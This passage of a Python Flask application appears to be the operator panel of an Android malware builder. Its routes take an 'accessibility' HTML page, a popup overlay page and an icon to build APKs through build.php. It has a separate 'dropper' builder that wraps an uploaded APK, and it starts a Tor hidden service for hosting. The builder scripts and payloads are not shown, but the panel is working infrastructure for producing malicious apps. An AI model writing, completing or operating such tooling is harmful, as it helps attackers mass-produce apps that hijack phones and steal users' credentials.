        "for i in $(seq 1 20); do [ -s /var/lib/mirage-tor/hs/hostname ] && break; sleep 0.5; done"
    )
    res = subprocess.run(
        ['wsl', '-d', 'Ubuntu-24.04', '-u', 'root', '-e', 'bash', '-c', tor_cmd],
        cwd=BASE_DIR,
        capture_output=True,
        text=True,
        timeout=60,
    )
    st = _tor_status()
    st['ok'] = (res.returncode == 0 and st.get('running', False))
    if not st['ok']:
        st['error'] = (res.stderr or res.stdout or 'Failed to start Tor daemon').strip()[-300:]
    return jsonify(st), (200 if st['ok'] else 500)


@app.route('/')
@login_required
def upload_form():
    return render_template('index.html', apk_files=_list_apks(_resolve_output_folder('APK_FOLDER', 'LOCAL_APK_FOLDER')))


@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username', '').strip()
        password = request.form.get('password', '')
        if username in ADMINS and _verify_password(ADMINS[username], password):
            session['logged_in'] = True
            session['user'] = username
            session['is_admin'] = True
            return redirect(url_for('upload_form'))
        elif username in USERS and _verify_password(USERS[username], password):
            session['logged_in'] = True
            session['user'] = username
            session['is_admin'] = False
            return redirect(url_for('upload_form'))
        return render_template('login.html', error='Invalid username or password.')
    return render_template('login.html')


@app.route('/logout')
def logout():
    staging_id = session.get('staging_id')
    if staging_id and re.fullmatch(r'[a-f0-9]{32}', staging_id):
        shutil.rmtree(os.path.join(CONFIG['JOB_TEMP_ROOT'], f"stage_{staging_id}"), ignore_errors=True)
    session.clear()
    return redirect(url_for('login'))


@app.route('/admin')
@admin_required
def admin_panel():
    return render_template('admin_panel.html', users=USERS.keys(), admins=ADMINS.keys())


@app.route('/admin/add_user', methods=['POST'])
@admin_required
def add_user():
    username = request.form.get('username', '').strip()
    password = request.form.get('password', '')
    if not _RE_USERNAME.match(username) or not (1 <= len(password) <= 128) or '\n' in password or '\r' in password:
        abort(400, description="Invalid username or password format")
    USERS[username] = generate_password_hash(password, method='pbkdf2:sha256')
    save_credentials(CONFIG['USERS_FILE'], USERS)
    return redirect(url_for('admin_panel'))


@app.route('/admin/delete_user/<username>')
@admin_required
def delete_user(username):
    if username in USERS:
        del USERS[username]
        save_credentials(CONFIG['USERS_FILE'], USERS)
    return redirect(url_for('admin_panel'))


@app.route('/execute', methods=['GET'])
@login_required
def execute_php():
    validated = validate_build_args(request.args, BUILD_PARAM_SCHEMA)
    staging_dir = _get_session_staging_dir()
    staged_files = [
        (os.path.join(staging_dir, '2.html'), '2.html'),
        (os.path.join(staging_dir, '1.html'), '1.html'),
        (os.path.join(staging_dir, '1.png'), '1.png'),
    ]
    _run_isolated_job('build.php', validated, staged_files)
    return redirect(url_for('upload_form'))


@app.route('/dropper')
@login_required
def dropper_page():
    return render_template('dropper.html', apk_filesdropper=_list_apks(_resolve_output_folder('DROPPERAPK_FOLDER', 'LOCAL_DROPPERAPK_FOLDER')))


@app.route('/executedropper', methods=['GET'])
@login_required
def execute_phpdropper():
    validated = validate_build_args(request.args, DROPPER_PARAM_SCHEMA)
    staging_dir = _get_session_staging_dir()
    staged_files = [
        (os.path.join(staging_dir, '8.png'), '8.png'),
        (os.path.join(staging_dir, '156.apk'), '156.apk'),
    ]
    _run_isolated_job('dropper.php', validated, staged_files)
    return redirect(url_for('dropper_page'))


@app.route('/uploaddropper', methods=['POST'])
@login_required
def uploaddropper_files():
    staging_dir = _get_session_staging_dir()
    staged = []
    if _validate_and_save_upload(request.files.get('icondrop'), os.path.join(staging_dir, '8.png'), 'png'):
        staged.append('8.png')
    if _validate_and_save_upload(request.files.get('apkfile'), os.path.join(staging_dir, '156.apk'), 'apk'):
        staged.append('156.apk')
    if request.headers.get('X-Requested-With') == 'XMLHttpRequest':
        return jsonify({'ok': True, 'staged': staged})
    return redirect(url_for('dropper_page'))


@app.route('/upload', methods=['POST'])
@login_required
def upload_files():
    staging_dir = _get_session_staging_dir()
    staged = []
    if _validate_and_save_upload(request.files.get('htmlaccessibility'), os.path.join(staging_dir, '2.html'), 'html'):
        staged.append('2.html')
    if _validate_and_save_upload(request.files.get('htmlpopup'), os.path.join(staging_dir, '1.html'), 'html'):
        staged.append('1.html')
    if _validate_and_save_upload(request.files.get('icon'), os.path.join(staging_dir, '1.png'), 'png'):
        staged.append('1.png')
    if request.headers.get('X-Requested-With') == 'XMLHttpRequest':
        return jsonify({'ok': True, 'staged': staged})
    return redirect(url_for('upload_form'))


def _safe_apk_path(folder, filename):
    base_dir = os.path.realpath(folder)
    safe_name = os.path.basename(filename)
    target = os.path.realpath(os.path.join(base_dir, safe_name))
    if not target.startswith(base_dir + os.sep) or not os.path.isfile(target):
        abort(404)
    return target


@app.route('/download/<filename>', methods=['GET'])
@login_required
def download_file(filename):
    return send_file(_safe_apk_path(_resolve_output_folder('APK_FOLDER', 'LOCAL_APK_FOLDER'), filename), as_attachment=True)


@app.route('/delete/<filename>', methods=['GET'])
@login_required
def delete_file(filename):
    os.remove(_safe_apk_path(_resolve_output_folder('APK_FOLDER', 'LOCAL_APK_FOLDER'), filename))
    return redirect(url_for('upload_form'))


@app.route('/downloaddropper/<filename>', methods=['GET'])
@login_required
def downloaddropper_file(filename):
    return send_file(_safe_apk_path(_resolve_output_folder('DROPPERAPK_FOLDER', 'LOCAL_DROPPERAPK_FOLDER'), filename), as_attachment=True)


@app.route('/deletedropper/<filename>', methods=['GET'])
@login_required
def deletedropper_file(filename):
    os.remove(_safe_apk_path(_resolve_output_folder('DROPPERAPK_FOLDER', 'LOCAL_DROPPERAPK_FOLDER'), filename))
    return redirect(url_for('dropper_page'))


@app.errorhandler(400)
@app.errorhandler(403)
@app.errorhandler(404)
@app.errorhandler(413)
def handle_http_error(err):
    return jsonify({'error': err.name, 'detail': err.description}), err.code


if __name__ == '__main__':
    _cleanup_stale_jobs()
    _ensure_endpoint_server()
    host = os.environ.get('BUILDER_HOST', '127.0.0.1')
    port = int(os.environ.get('BUILDER_PORT', '3001'))
    threads = int(os.environ.get('BUILDER_THREADS', '4'))
    serve(app, host=host, port=port, threads=threads)
